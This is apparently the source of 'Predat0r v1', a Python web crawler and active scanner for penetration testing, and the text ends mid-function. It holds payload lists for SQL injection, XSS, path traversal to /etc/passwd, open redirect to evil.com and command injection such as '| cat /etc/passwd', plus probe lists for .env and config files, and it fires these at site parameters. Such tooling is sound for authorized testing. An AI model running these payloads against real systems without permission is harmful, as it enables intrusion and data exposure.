#!/usr/bin/env python3
"""
Predat0r v1 - Pro Web Crawler / Recon + Active Discovery Framework
Coded by Morgan
Improvements by CPTS Mentor Session:
  - Separated recon/attack phases
  - Engagement timer + log
  - CMS-specific checks
  - Screenshot capture (Playwright)
  - CVSS severity scores
  - HTML report generator
  - Slack/Discord notifications
⚠️  Only use on systems you have EXPLICIT written permission to test.
"""

import requests
import hashlib
import argparse
import logging
import random
import signal
import fnmatch
import time
import json
import sys
import re
import os
import ipaddress
import tempfile
import shutil
import itertools

from bs4 import BeautifulSoup, Comment
from urllib.parse import urljoin, urlparse, urlsplit, urlunsplit, parse_qsl, urlencode
from urllib.robotparser import RobotFileParser
from collections import deque
from concurrent.futures import ThreadPoolExecutor, as_completed
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry
from threading import Semaphore, Lock
from datetime import datetime

# ══════════════════════════════════════════
#  COLORS
# ══════════════════════════════════════════
RED    = "\033[91m"
GREEN  = "\033[92m"
YELLOW = "\033[93m"
WHITE  = "\033[97m"
GRAY   = "\033[90m"
BOLD   = "\033[1m"
DIM    = "\033[2m"
RESET  = "\033[0m"

# Aliases — keeps rest of code working
BLUE = WHITE
CYAN = WHITE

# ══════════════════════════════════════════
#  BANNER
# ══════════════════════════════════════════
def banner():
    import sys

    ascii_lines = [
        f"{BOLD}{WHITE}    +----------------------------------------------------------+",
        "    |                                                          |",
        "    |  ########  ########  ########  ########  ########  ########  |",
        "    |  ##    ##  ##    ##  ##        ##    ##  ##    ##  ##    ##  |",
        "    |  ########  ########  ######    ##    ##  ########  ########  |",
        "    |  ##        ##  ##    ##        ##    ##  ##    ##  ##    ##  |",
        "    |  ##        ##   ###  ########  ########  ##    ##  ##    ##  |",
        "    |                                                          |",
        f"    |   {GREEN}PREDAT0R — Web Crawler + Active Recon Framework{WHITE}      |",
        f"    |   {GRAY}version 1.0  |  coded by Morgan{WHITE}                      |",
        "    |                                                          |",
        f"    |   {RED}! authorized use only{WHITE}                                 |",
        f"    +----------------------------------------------------------+{RESET}",
    ]

    for line in ascii_lines:
        sys.stdout.write(line + "\n")
        sys.stdout.flush()
        time.sleep(0.10)

    print()

# ══════════════════════════════════════════
#  NEW: CVSS SEVERITY SCORES
# ══════════════════════════════════════════
SEVERITY_SCORE = {
    "rce":           {"label": "CRITICAL", "cvss": "10.0", "color": RED},
    "sqli":          {"label": "HIGH",     "cvss": "8.5",  "color": RED},
    "lfi":           {"label": "HIGH",     "cvss": "8.0",  "color": RED},
    "xss":           {"label": "MEDIUM",   "cvss": "6.5",  "color": YELLOW},
    "open_redirect": {"label": "MEDIUM",   "cvss": "6.0",  "color": YELLOW},
    "idor":          {"label": "MEDIUM",   "cvss": "5.5",  "color": YELLOW},
    "csrf":          {"label": "MEDIUM",   "cvss": "5.0",  "color": YELLOW},
    "upload":        {"label": "MEDIUM",   "cvss": "5.0",  "color": YELLOW},
    "header":        {"label": "LOW",      "cvss": "3.0",  "color": CYAN},
    "cookie":        {"label": "LOW",      "cvss": "3.0",  "color": CYAN},
    "info":          {"label": "INFO",     "cvss": "0.0",  "color": WHITE},
}

# ══════════════════════════════════════════
#  NEW: CMS-SPECIFIC ATTACK PATHS
# ══════════════════════════════════════════
CMS_PATHS = {
    "WordPress": [
        "/wp-config.php",
        "/wp-admin/",
        "/wp-login.php",
        "/?author=1",
        "/xmlrpc.php",
        "/wp-json/wp/v2/users",
        "/wp-content/debug.log",
        "/wp-config.php.bak",
        "/.wp-config.php.swp",
        "/wp-content/uploads/",
    ],
    "Joomla": [
        "/administrator/",
        "/configuration.php",
        "/cache/",
        "/tmp/",
        "/libraries/",
        "/components/",
        "/plugins/",
        "/includes/",
        "/installation/",
        "/administrator/index.php",
    ],
    "Drupal": [
        "/user/login",
        "/admin/",
        "/CHANGELOG.txt",
        "/core/CHANGELOG.txt",
        "/sites/default/settings.php",
        "/sites/default/files/",
        "/?q=admin",
        "/node/1",
        "/update.php",
    ],
    "Laravel": [
        "/.env",
        "/.env.local",
        "/.env.production",
        "/storage/logs/laravel.log",
        "/public/storage/",
        "/api/",
        "/telescope",
        "/horizon",
        "/storage/",
    ],
    "Django": [
        "/admin/",
        "/api/",
        "/static/",
        "/media/",
        "/__debug__/",
        "/api/schema/",
        "/api/docs/",
    ],
}

# ══════════════════════════════════════════
#  CONSTANTS (from v6)
# ══════════════════════════════════════════
SKIP_EXT = {
    ".png",".jpg",".jpeg",".gif",".svg",".css",
    ".woff",".woff2",".ttf",".ico",".mp4",".webm",
    ".zip",".exe",".dmg",".tar",".gz",".rar",
    ".pdf",".doc",".docx",".xls",".xlsx",".ppt",".pptx"
}

INTERESTING_KEYWORDS = [
    "login","admin","api","config","backup","upload",
    "dashboard","panel","token","secret","password",
    "debug",".env",".bak","swagger","graphql",
    "phpmyadmin","wp-admin","actuator","console",
    "shell","exec","cmd","setup","install","reset",
    "forgot","register","oauth","auth","key","access",
    "user","account","profile","edit","delete","update"
]

INTERESTING_PARAMS = [
    "id","file","path","url","redirect","page","cmd",
    "query","search","target","dest","next","return",
    "ref","src","load","include","read","exec","command",
    "template","lang","dir","view","doc","report","callback",
    "jsonp","token","key","user","uid","username","email"
]

TRACKING_PARAMS = {
    "utm_source","utm_medium","utm_campaign","utm_term",
    "utm_content","fbclid","gclid","msclkid","_ga","ref"
}

RISKY_PARAMS = {
    "redirect":  "open_redirect",
    "url":       "open_redirect",
    "dest":      "open_redirect",
    "next":      "open_redirect",
    "return":    "open_redirect",
    "target":    "open_redirect",
    "file":      "lfi",
    "path":      "lfi",
    "include":   "lfi",
    "load":      "lfi",
    "read":      "lfi",
    "dir":       "lfi",
    "cmd":       "rce",
    "exec":      "rce",
    "command":   "rce",
    "id":        "idor",
    "user":      "idor",
    "uid":       "idor",
    "q":         "sqli",
    "search":    "sqli",
    "query":     "sqli",
    "callback":  "open_redirect",
    "jsonp":     "open_redirect"
}

MUTATION_PAYLOADS = {
    "sqli": [
        "'", "''", "' OR '1'='1", "' OR 1=1--",
        "1 AND 1=1", "1 AND 1=2",
        "1; SELECT 1--", "1 UNION SELECT NULL--",
        "admin'--", "' OR 'x'='x"
    ],
    "xss": [
        "<script>alert(1)</script>",
        '"><script>alert(1)</script>',
        "<img src=x onerror=alert(1)>",
        "javascript:alert(1)",
        "'><svg onload=alert(1)>",
        "${7*7}", "{{7*7}}"
    ],
    "lfi": [
        "../etc/passwd",
        "../../etc/passwd",
        "../../../etc/passwd",
        "....//....//etc/passwd",
        "/etc/passwd",
        "C:\\Windows\\system32\\drivers\\etc\\hosts",
        "..%2F..%2Fetc%2Fpasswd",
        "php://filter/convert.base64-encode/resource=index.php"
    ],
    "open_redirect": [
        "https://evil.com",
        "//evil.com",
        "https://evil.com/",
        "javascript:alert(1)",
        "//evil.com/%2F..",
        "https:evil.com"
    ],
    "rce": [
        "id", "whoami", "ls", "dir",
        ";id", "|id", "&&id",
        "`id`", "$(id)",
        ";ls -la", "| cat /etc/passwd"
    ],
    "idor": [
        "0", "1", "2", "99", "100",
        "-1", "999999",
        "admin", "null", "undefined",
        "00000000-0000-0000-0000-000000000000"
    ]
}

CSRF_PATTERN = re.compile(
    r'csrf|_token|xsrf|antiforgery|requestverificationtoken|'
    r'authenticity_token|__requestverificationtoken|nonce|'
    r'_wpnonce|form_key|security_token',
    re.IGNORECASE
)

SECURITY_HEADERS = [
    "Content-Security-Policy","X-Frame-Options",
    "Strict-Transport-Security","X-Content-Type-Options",
    "Referrer-Policy","Permissions-Policy",
    "Cross-Origin-Opener-Policy","Cross-Origin-Resource-Policy"
]

TECH_SIGNATURES = {
    "WordPress":  ["wp-content","wp-includes","xmlrpc.php","/wp-json/"],
    "Laravel":    ["laravel_session","XSRF-TOKEN","laravel"],
    "Django":     ["csrfmiddlewaretoken","__django","django"],
    "Express":    ["X-Powered-By: Express","connect.sid"],
    "ASP.NET":    ["__VIEWSTATE","X-AspNet-Version","ASP.NET"],
    "Joomla":     ["joomla","/components/com_","Joomla!"],
    "Drupal":     ["Drupal.settings","drupal.js","X-Generator: Drupal"],
    "React":      ["__NEXT_DATA__","_next/","react","__reactFiber"],
    "Vue":        ["__vue__","vue.min.js","nuxt","__vue_app__"],
    "Angular":    ["ng-version","angular.min.js","ng-app","__ngContext__"],
    "Cloudflare": ["__cfduid","cf-ray","cloudflare"],
    "Akamai":     ["akamai","AkamaiGHost","x-akamai"],
    "Nginx":      ["nginx"],
    "Apache":     ["Apache","mod_"],
    "IIS":        ["IIS","X-Powered-By: ASP.NET","X-AspNet-Version"]
}

WAF_SIGNATURES = {
    "Cloudflare":  ["cf-ray","cloudflare","__cfduid","Cloudflare"],
    "Akamai":      ["akamai","x-akamai-transformed","AkamaiGHost"],
    "AWS WAF":     ["x-amzn-requestid","x-amz-cf-id","awselb"],
    "ModSecurity": ["mod_security","NOYB","406 Not Acceptable"],
    "F5 BIG-IP":   ["BigIP","F5","TS01"],
    "Imperva":     ["incapsula","visid_incap","_incap_ses"],
    "Wordfence":   ["wordfence","wfwaf","Wordfence"]
}

DOM_XSS_SINKS = [
    "innerHTML", "outerHTML", "document.write", "document.writeln",
    "eval(", "setTimeout(", "setInterval(", "Function(",
    "location.href", "location.replace", "location.assign",
    "window.location", "document.location"
]

SENSITIVE_PATHS = [
    "/.git/HEAD","/.git/config","/.env","/.env.local",
    "/.env.production","/backup/","/dump.sql",
    "/phpinfo.php","/server-status","/server-info",
    "/actuator/health","/actuator/env","/actuator/mappings",
    "/wp-config.php","/config.php","/settings.php",
    "/admin/config","/.htaccess","/.htpasswd",
    "/crossdomain.xml","/api/swagger.json",
    "/api/openapi.json","/v1/api-docs","/swagger-ui.html",
    "/graphql","/api/graphql","/__graphql",
    "/api/v1","/api/v2","/api/v3",
    "/metrics","/health","/debug","/trace",
    "/.svn/entries","/.DS_Store","/web.config"
]

API_PATHS = [
    "/swagger.json","/swagger.yaml","/openapi.json",
    "/openapi.yaml","/api-docs","/v1/api-docs",
    "/swagger-ui.html","/graphql","/graphiql",
    "/api/graphql","/__graphql","/altair"
]

PRIVATE_RANGES = [
    ipaddress.ip_network("127.0.0.0/8"),
    ipaddress.ip_network("10.0.0.0/8"),
    ipaddress.ip_network("172.16.0.0/12"),
    ipaddress.ip_network("192.168.0.0/16"),
    ipaddress.ip_network("169.254.0.0/16"),
]

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 Chrome/119.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/118.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/121.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_1) AppleWebKit/605.1.15 Version/17.1 Safari/605.1.15"
]

SEV_WEIGHTS  = {"critical":10,"high":6,"medium":3,"low":1,"info":0}
SEV_COLOR    = {"critical":RED,"high":RED,"medium":YELLOW,"low":CYAN,"info":WHITE}

# ══════════════════════════════════════════
#  GLOBAL STATE
# ══════════════════════════════════════════
_shutdown        = False
_visited_lock    = Lock()
_results_lock    = Lock()
_host_sems       = {}
_host_sems_lock  = Lock()
_host_last_req   = {}
_host_time_lock  = Lock()
_robots_cache    = {}
_robots_lock     = Lock()
_content_hashes  = set()
_hash_lock       = Lock()
MAX_HASH_CACHE   = 50_000

# ══════════════════════════════════════════
#  NEW: ENGAGEMENT TIMER
# ══════════════════════════════════════════
ENGAGEMENT_START = datetime.now()

def log_engagement(message, log_file="engagement_log.txt"):
    """Write timestamped entry to engagement log."""
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    entry = f"[{timestamp}] {message}"
    print(f"{CYAN}{entry}{RESET}")
    with open(log_file, "a") as f:
        f.write(entry + "\n")

def get_duration():
    """Return human-readable scan duration."""
    delta = datetime.now() - ENGAGEMENT_START
    seconds = int(delta.total_seconds())
    hours, remainder = divmod(seconds, 3600)
    minutes, secs = divmod(remainder, 60)
    if hours > 0:
        return f"{hours}h {minutes}m {secs}s"
    elif minutes > 0:
        return f"{minutes}m {secs}s"
    else:
        return f"{secs}s"

def handle_signal(sig, frame):
    global _shutdown
    log_engagement(f"Scan interrupted after {get_duration()}")
    print(f"\n{YELLOW}[!] Interrupt — saving state...{RESET}")
    _shutdown = True

signal.signal(signal.SIGINT,  handle_signal)
signal.signal(signal.SIGTERM, handle_signal)

# ══════════════════════════════════════════
#  NEW: NOTIFICATIONS (Slack/Discord)
# ══════════════════════════════════════════
def notify(webhook_url, message, severity="info"):
    """
    Send notification to Slack or Discord webhook.
    Works with both — same payload format.
    """
    if not webhook_url:
        return
    colors = {
        "critical": "🔴",
        "high":     "🟠",
        "medium":   "🟡",
        "low":      "🔵",
        "info":     "⚪"
    }
    icon = colors.get(severity, "⚪")
    payload = {"text": f"{icon} *Predat0r v1* | {message}"}
    try:
        requests.post(webhook_url, json=payload, timeout=5)
    except Exception:
        pass

# ══════════════════════════════════════════
#  LOGGER
# ══════════════════════════════════════════
def setup_logger(verbose=False, silent=False):
    level = logging.ERROR if silent else (logging.DEBUG if verbose else logging.INFO)
    logging.basicConfig(
        format="%(asctime)s [%(levelname)s] %(message)s",
        datefmt="%H:%M:%S", level=level
    )
    return logging.getLogger("predat0r")

# ══════════════════════════════════════════
#  SCOPE
# ══════════════════════════════════════════
class Scope:
    def __init__(self, allowed_domain, allow_subdomains=False,
                 allow_private=False, allowed_ports=None,
                 denylist_hosts=None, denylist_paths=None):
        self.allowed_domain   = allowed_domain.lower().split(":")[0]
        self.allow_subdomains = allow_subdomains
        self.allow_private    = allow_private
        self.allowed_ports    = set(allowed_ports) if allowed_ports else {80, 443, 8080, 8443}
        self.denylist_hosts   = set(denylist_hosts or [])
        self.denylist_paths   = list(denylist_paths or [])

    def allowed(self, url):
        try:
            p = urlsplit(url)
            if p.scheme not in ("http","https"):
                return False, f"bad_scheme:{p.scheme}"
            host = (p.hostname or "").lower()
            port = p.port or (443 if p.scheme == "https" else 80)
            if host in self.denylist_hosts:
                return False, f"denylisted_host:{host}"
            for dp in self.denylist_paths:
                if fnmatch.fnmatch(p.path, dp):
                    return False, f"denylisted_path:{p.path}"
            if port not in self.allowed_ports:
                return False, f"port:{port}"
            if not self.allow_private and _is_private_ip(host):
                return False, "private_ip"
            base = self.allowed_domain
            if self.allow_subdomains:
                if host != base and not host.endswith("." + base):
                    return False, f"out_of_scope:{host}"
            else:
                if host != base:
                    return False, f"out_of_scope:{host}"
            return True, ""
        except Exception as e:
            return False, str(e)

    def allowed_redirect(self, from_url, to_url):
        ok, _ = self.allowed(to_url)
        return ok

# ══════════════════════════════════════════
#  URL / IP HELPERS
# ══════════════════════════════════════════
def _is_private_ip(host):
    try:
        ip = ipaddress.ip_address(host)
        return any(ip in net for net in PRIVATE_RANGES)
    except ValueError:
        return False

def canonical_url(u, allow_private=False):
    try:
        p = urlsplit(u.strip())
        if p.scheme not in ("http","https"):
            return None
        host = p.hostname or ""
        if not allow_private and _is_private_ip(host):
            return None
        netloc = p.netloc.lower()
        if p.scheme == "http"  and netloc.endswith(":80"):  netloc = netloc[:-3]
        if p.scheme == "https" and netloc.endswith(":443"): netloc = netloc[:-4]
        q = [(k,v) for k,v in parse_qsl(p.query, keep_blank_values=True)
             if k.lower() not in TRACKING_PARAMS]
        query = urlencode(sorted(q))
        path  = p.path.rstrip("/") or "/"
        return urlunsplit((p.scheme, netloc, path, query, ""))
    except Exception:
        return None

def should_skip(url):
    path = urlsplit(url).path.lower()
    return any(path.endswith(ext) for ext in SKIP_EXT)

def hash_content(content):
    return hashlib.md5(content).hexdigest()

def is_duplicate_content(chash):
    with _hash_lock:
        if chash in _content_hashes:
            return True
        if len(_content_hashes) < MAX_HASH_CACHE:
            _content_hashes.add(chash)
        return False

# ══════════════════════════════════════════
#  PER-HOST RATE LIMITING
# ══════════════════════════════════════════
def get_host_sem(host, limit=2):
    with _host_sems_lock:
        if host not in _host_sems:
            _host_sems[host] = Semaphore(limit)
        return _host_sems[host]

def enforce_host_delay(host, min_delay):
    with _host_time_lock:
        last    = _host_last_req.get(host, 0)
        elapsed = time.time() - last
        if elapsed < min_delay:
            time.sleep(min_delay - elapsed + random.uniform(0, 0.3))
        _host_last_req[host] = time.time()

# ══════════════════════════════════════════
#  ROBOTS.TXT
# ══════════════════════════════════════════
def get_robots(session, base_url, user_agent, logger):
    host = urlparse(base_url).netloc
    with _robots_lock:
        if host in _robots_cache:
            return _robots_cache[host]
    rp = RobotFileParser()
    robots_url = base_url.rstrip("/") + "/robots.txt"
    try:
        r = session.get(robots_url, timeout=10)
        if r.status_code == 200:
            rp.parse(r.text.splitlines())
            logger.info(f"{CYAN}[robots.txt] {robots_url}{RESET}")
    except Exception as e:
        logger.debug(f"robots.txt error: {e}")
    with _robots_lock:
        _robots_cache[host] = rp
    return rp

def robots_raw_info(session, base_url, logger):
    disallowed, sitemaps = [], []
    try:
        r = session.get(base_url.rstrip("/") + "/robots.txt", timeout=10)
        if r.status_code == 200:
            for line in r.text.splitlines():
                line = line.strip()
                if line.lower().startswith("disallow:"):
                    p = line.split(":",1)[1].strip()
                    if p: disallowed.append(p)
                elif line.lower().startswith("sitemap:"):
                    sm = line.split(":",1)[1].strip()
                    if sm: sitemaps.append(sm)
    except Exception:
        pass
    return disallowed, sitemaps

# ══════════════════════════════════════════
#  SITEMAP
# ══════════════════════════════════════════
def fetch_sitemap(session, urls, base_url, logger,
                  allow_private=False, visited_sms=None):
    if visited_sms is None:
        visited_sms = set()
    found = []
    if not urls:
        urls = [base_url.rstrip("/") + "/sitemap.xml"]
    for sm_url in urls:
        if sm_url in visited_sms:
            continue
        visited_sms.add(sm_url)
        try:
            r = session.get(sm_url, timeout=10)
            if r.status_code == 200:
                logger.info(f"{CYAN}[sitemap] {sm_url}{RESET}")
                soup = BeautifulSoup(r.text, "xml")
                sub  = [s.find("loc").text.strip()
                        for s in soup.find_all("sitemap") if s.find("loc")]
                if sub:
                    found.extend(fetch_sitemap(
                        session, sub, base_url, logger, allow_private, visited_sms))
                for loc in soup.find_all("loc"):
                    u = canonical_url(loc.text.strip(), allow_private)
                    if u: found.append(u)
        except Exception as e:
            logger.debug(f"sitemap error: {e}")
    return found

# ══════════════════════════════════════════
#  SESSION
# ══════════════════════════════════════════
def make_session(args, cookies):
    s = requests.Session()
    retry = Retry(total=3, backoff_factor=1.0,
                  status_forcelist=[500,502,503,504])
    s.mount("http://",  HTTPAdapter(max_retries=retry))
    s.mount("https://", HTTPAdapter(max_retries=retry))
    ua = args.user_agent or random.choice(USER_AGENTS)
    s.headers.update({
        "User-Agent":      ua,
        "Accept-Language": "en-US,en;q=0.9",
        "Accept":          "text/html,application/xhtml+xml,*/*;q=0.8",
        "Accept-Encoding": "gzip, deflate",
        "DNT":             "1"
    })
    if args.burp:
        s.proxies = {"http": "http://127.0.0.1:8080",
                     "https":"http://127.0.0.1:8080"}
        s.verify  = False
        import urllib3
        urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
        print(f"{YELLOW}[*] Burp proxy → 127.0.0.1:8080{RESET}")
        print(f"{RED}[!] WARNING: SSL verification DISABLED for Burp mode{RESET}")
    else:
        s.verify = True
    if cookies:
        for k,v in cookies.items():
            s.cookies.set(k, v)
        print(f"{GREEN}[*] Auth cookies: {list(cookies.keys())}{RESET}")
    return s

def rotate_ua(session):
    session.headers.update({"User-Agent": random.choice(USER_AGENTS)})

# ══════════════════════════════════════════
#  NEW: SCREENSHOT CAPTURE
# ══════════════════════════════════════════
def take_screenshot(url, output_dir, logger):
    """
    Take screenshot of a URL using Playwright.
    Install: pip install playwright && playwright install chromium
    """
    try:
        from playwright.sync_api import sync_playwright
    except ImportError:
        logger.debug("Playwright not installed — skipping screenshot")
        return None

    screenshots_dir = os.path.join(output_dir, "screenshots")
    os.makedirs(screenshots_dir, exist_ok=True)

    safe_name = re.sub(r'[^a-zA-Z0-9]', '_', url)[:80]
    screenshot_path = os.path.join(screenshots_dir, f"{safe_name}.png")

    try:
        with sync_playwright() as p:
            browser = p.chromium.launch(headless=True,
                args=["--no-sandbox","--disable-dev-shm-usage"])
            page = browser.new_page(
                ignore_https_errors=True,
                viewport={"width": 1280, "height": 720}
            )
            page.goto(url, wait_until="networkidle", timeout=15000)
            page.screenshot(path=screenshot_path, full_page=False)
            browser.close()
        return screenshot_path
    except Exception as e:
        logger.debug(f"Screenshot failed for {url}: {e}")
        return None

# ══════════════════════════════════════════
#  NEW: CMS-SPECIFIC CHECKS
# ══════════════════════════════════════════
def probe_cms_paths(session, base_url, detected_technologies, scope, logger, webhook=None):
    """
    When a CMS is detected, probe CMS-specific attack paths.
    """
    findings = []
    cms_list = [t for t in detected_technologies if t in CMS_PATHS]

    if not cms_list:
        return findings

    for cms in cms_list:
        print(f"\n{CYAN}[*] CMS detected: {cms} — probing specific paths...{RESET}")
        log_engagement(f"CMS detected: {cms} — running specific checks")

        for path in CMS_PATHS[cms]:
            url = base_url.rstrip("/") + path
            ok, _ = scope.allowed(url)
            if not ok:
                continue
            try:
                r = session.get(url, timeout=8, allow_redirects=False)
                if r.status_code in (200, 301, 302, 401, 403):
                    color = RED if r.status_code == 200 else YELLOW
                    sev_info = SEVERITY_SCORE.get("info", {})

                    # Assign severity based on what was found
                    if any(x in path for x in ["config","env","passwd","log"]):
                        sev = "high"
                        sev_info = SEVERITY_SCORE["sqli"]  # reuse high
                    elif r.status_code == 200:
                        sev = "medium"
                    else:
                        sev = "low"

                    finding = {
                        "cms":    cms,
                        "url":    url,
                        "path":   path,
                        "status": r.status_code,
                        "size":   len(r.content),
                        "sev":    sev
                    }
                    findings.append(finding)

                    print(f"  {color}[{r.status_code}]{RESET} "
                          f"{BOLD}{cms}{RESET} → {path} "
                          f"({len(r.content)}b)")

                    # Notify on critical finds
                    if r.status_code == 200 and sev == "high":
                        msg = f"CMS sensitive path exposed: {url} [{r.status_code}]"
                        log_engagement(f"[HIGH] {msg}")
                        notify(webhook, msg, "high")

            except Exception as e:
                logger.debug(f"CMS probe error {url}: {e}")

    return findings

# ══════════════════════════════════════════
#  PARAMETER MUTATION ENGINE (from v6)
# ══════════════════════════════════════════
def mutate_params(session, url, params, args, logger, scope):
    findings = []
    if not params:
        return findings
    try:
        baseline = session.get(url, timeout=args.timeout)
        baseline_hash   = hash_content(baseline.content)
        baseline_status = baseline.status_code
        baseline_length = len(baseline.content)
    except Exception:
        return findings

    parsed = urlsplit(url)

    for param_info in params:
        param     = param_info["param"]
        risk_type = param_info.get("risk_type","info")
        if risk_type not in MUTATION_PAYLOADS:
            continue
        payloads = MUTATION_PAYLOADS[risk_type][:5]
        time.sleep(random.uniform(0.3, 0.8))

        for payload in payloads:
            if _shutdown:
                return findings
            q_params = parse_qsl(parsed.query, keep_blank_values=True)
            mutated_q = [(k, payload if k == param else v) for k, v in q_params]
            mutated_url = urlunsplit((
                parsed.scheme, parsed.netloc, parsed.path,
                urlencode(mutated_q), ""
            ))
            ok, _ = scope.allowed(mutated_url)
            if not ok:
                continue
            try:
                enforce_host_delay(parsed.netloc, args.delay_min)
                resp = session.get(mutated_url, timeout=args.timeout,
                                   allow_redirects=True)
                time.sleep(random.uniform(0.2, 0.5))

                mut_status = resp.status_code
                mut_length = len(resp.content)
                mut_hash   = hash_content(resp.content)
                status_diff = mut_status != baseline_status
                length_diff = abs(mut_length - baseline_length)
                length_pct  = (length_diff / max(baseline_length, 1)) * 100
                signals = []
                if status_diff:
                    signals.append(f"status:{baseline_status}→{mut_status}")
                if length_pct > 20:
                    signals.append(f"length_diff:{length_diff}b ({length_pct:.0f}%)")

                sqli_errors = ["sql syntax","mysql_fetch","ORA-","sqlite_",
                               "pg_query","syntax error","SQLSTATE",
                               "Microsoft OLE DB","Unclosed quotation"]
                if risk_type == "sqli":
                    for err in sqli_errors:
                        if err.lower() in resp.text.lower():
                            signals.append(f"sql_error:{err}")
                lfi_indicators = ["root:x:0:0","bin:x:1:","daemon:",
                                  "[boot loader]","\\WINDOWS\\"]
                if risk_type == "lfi":
                    for ind in lfi_indicators:
                        if ind in resp.text:
                            signals.append(f"lfi_indicator:{ind}")
                if risk_type == "xss":
                    if payload in resp.text:
                        signals.append("xss_reflected")
                if risk_type == "open_redirect":
                    loc = resp.headers.get("Location","")
                    if "evil.com" in loc or payload in loc:
                        signals.append(f"redirect_to:{loc}")
                if risk_type == "rce":
                    rce_indicators = ["uid=","gid=","root","www-data","apache"]
                    for ind in rce_indicators:
                        if ind in resp.text:
                            signals.append(f"rce_output:{ind}")

                if signals:
                    sev = "high" if risk_type in ("sqli","lfi","rce","xss") else "medium"
                    cvss_info = SEVERITY_SCORE.get(risk_type, {})
                    finding = {
                        "type":     f"mutation_{risk_type}",
                        "sev":      sev,
                        "cvss":     cvss_info.get("cvss", "N/A"),
                        "url":      mutated_url,
                        "param":    param,
                        "payload":  payload,
                        "signals":  signals,
                        "baseline": {"status": baseline_status, "length": baseline_length},
                        "mutated":  {"status": mut_status, "length": mut_length}
                    }
                    findings.append(finding)
                    color = RED if sev == "high" else YELLOW
                    print(f"\n  {color}[MUTATION {risk_type.upper()}]{RESET} "
                          f"CVSS:{cvss_info.get('cvss','?')} "
                          f"param={param} payload={payload[:30]}")
                    print(f"    Signals: {', '.join(signals)}")

                    # Notify critical
                    if sev == "high" and hasattr(args, 'webhook'):
                        notify(args.webhook,
                               f"[{risk_type.upper()}] CVSS:{cvss_info.get('cvss','?')} "
                               f"param={param} @ {mutated_url}", sev)

            except Exception as e:
                logger.debug(f"[mutation error] {mutated_url}: {e}")

    return findings

# ══════════════════════════════════════════
#  TECHNOLOGY + WAF DETECTION
# ══════════════════════════════════════════
def detect_technologies(response, soup):
    combined  = response.text + str(response.headers) + str(response.cookies)
    detected  = []
    for tech, sigs in TECH_SIGNATURES.items():
        if any(s.lower() in combined.lower() for s in sigs):
            detected.append(tech)
    return list(set(detected))

def detect_waf(response):
    combined = str(response.headers) + response.text[:3000]
    for waf, sigs in WAF_SIGNATURES.items():
        if any(s.lower() in combined.lower() for s in sigs):
            return waf
    return None

# ══════════════════════════════════════════
#  ANOMALY DETECTION
# ══════════════════════════════════════════
_response_sizes   = []
_response_times   = []
_status_counts    = {}
_anomaly_lock     = Lock()

def record_response_metrics(status, size, duration):
    with _anomaly_lock:
        _response_sizes.append(size)
        _response_times.append(duration)
        _status_counts[status] = _status_counts.get(status, 0) + 1

def detect_anomalies(status, size, duration, url):
    anomalies = []
    with _anomaly_lock:
        if len(_response_sizes) > 10:
            avg_size = sum(_response_sizes[-20:]) / min(len(_response_sizes), 20)
            avg_time = sum(_response_times[-20:]) / min(len(_response_times), 20)
            if size > avg_size * 5:
                anomalies.append(f"unusual_size:{size}b (avg:{avg_size:.0f}b)")
            if duration > avg_time * 4 and duration > 5:
                anomalies.append(f"slow_response:{duration:.1f}s (avg:{avg_time:.1f}s)")
    if status in (500,502,503):
        anomalies.append(f"server_error:{status}")
    return anomalies

# ══════════════════════════════════════════
#  COOKIE + HEADER SECURITY
# ══════════════════════════════════════════
def check_cookie_security(response, page_url):
    issues = []
    raw_headers = response.raw.headers
    all_cookies = raw_headers.getlist("Set-Cookie") \
        if hasattr(raw_headers, "getlist") \
        else [response.headers.get("Set-Cookie","")]
    for cookie_str in all_cookies:
        if not cookie_str:
            continue
        c_lower = cookie_str.lower()
        name    = cookie_str.split("=")[0].strip()
        if "httponly" not in c_lower:
            issues.append(f"Cookie [{name}] missing HttpOnly @ {page_url}")
        if "secure" not in c_lower:
            issues.append(f"Cookie [{name}] missing Secure flag @ {page_url}")
        if "samesite" not in c_lower:
            issues.append(f"Cookie [{name}] missing SameSite @ {page_url}")
    return issues

def check_security_headers(response, page_url):
    return [h for h in SECURITY_HEADERS if h not in response.headers]

# ══════════════════════════════════════════
#  EXTRACTORS
# ══════════════════════════════════════════
def extract_links(soup, base_url, scope):
    links = set()
    for tag in soup.find_all("a", href=True):
        full  = urljoin(base_url, tag["href"]).split("#")[0]
        canon = canonical_url(full, scope.allow_private)
        if not canon or should_skip(canon):
            continue
        ok, _ = scope.allowed(canon)
        if ok:
            links.add(canon)
    return links

def extract_forms(soup, page_url):
    results, seen = [], set()
    for form in soup.find_all("form"):
        action  = form.get("action","") or ""
        method  = (form.get("method") or "GET").upper()
        enctype = form.get("enctype","")
        if action and not action.lower().startswith(("http","javascript","mailto")):
            action = urljoin(page_url, action)
        key = (page_url, action, method)
        if key in seen:
            continue
        seen.add(key)
        inputs = []
        for inp in form.find_all(["input","textarea","select","button"]):
            inputs.append({
                "name":         inp.get("name",""),
                "type":         inp.get("type","text"),
                "value":        inp.get("value",""),
                "placeholder":  inp.get("placeholder",""),
                "autocomplete": inp.get("autocomplete","")
            })
        has_csrf     = (any(CSRF_PATTERN.search(i["name"]) for i in inputs if i["name"])
                        or bool(soup.find("meta", attrs={"name": CSRF_PATTERN})))
        has_password = any(i["type"] == "password" for i in inputs)
        has_file     = any(i["type"] == "file"     for i in inputs)
        has_hidden   = any(i["type"] == "hidden"   for i in inputs)
        js_action    = action.lower().startswith("javascript:")
        results.append({
            "page":               page_url,
            "action":             action,
            "method":             method,
            "enctype":            enctype,
            "inputs":             inputs,
            "has_password_field": has_password,
            "has_file_upload":    has_file,
            "has_hidden_fields":  has_hidden,
            "has_csrf_token":     has_csrf,
            "javascript_action":  js_action
        })
    return results

def extract_comments(soup, page_url):
    seen, results = set(), []
    for comment in soup.find_all(string=lambda t: isinstance(t, Comment)):
        text = comment.strip()
        if text and text not in seen:
            seen.add(text)
